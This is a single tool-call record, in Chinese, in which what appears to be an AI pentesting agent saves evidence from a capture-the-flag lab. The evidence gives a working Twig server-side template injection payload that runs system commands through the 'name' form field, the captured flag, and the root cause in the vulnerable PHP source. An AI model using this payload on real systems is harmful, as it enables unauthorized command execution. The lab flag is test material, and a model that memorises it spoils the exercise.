# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"通过 Twig SSTI RCE 读取容器文件系统，确认 flag 并取得源码：\n命令 payload（POST / name 参数）：{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('cat /flag.txt; echo; cat /var/www/html/index.php; ...')}}\n观测 1：ls -la / 显示根目录存在 -rw-r--r-- 1 root root 45 May 27 2026 flag.txt（www-data 可读），另有 .dockerenv 证明运行于 Docker 容器。\n观测 2：cat /flag.txt 回显 flag{af836647-517f-415a-a0a8-90b9bd2115e7}。\n观测 3：/var/www/html/index.php 源码显示 $name = htmlspecialchars($_POST['name'])，随后用 Twig_Loader_String 作为字符串模板执行 $twig-\u003erender('\u003cstrong\u003e' . $name . ' is in stock! ...')；autoescape=html、移除了 Sandbox 扩展、optimizations=0。说明 htmlspecialchars 无法阻止 SSTI，根因是用户输入被当作模板源码而非模板变量。\n含义：完整利用链为 首页表单 name → Twig_Loader_String SSTI → RCE(www-data) → 读取 /flag.txt，flag 已取得并可由上述单次请求复现。","evidence_id":"xbow104-flag-obtained","identifier":"save_flag_evidence","tool_name":"do_http_request"}
```

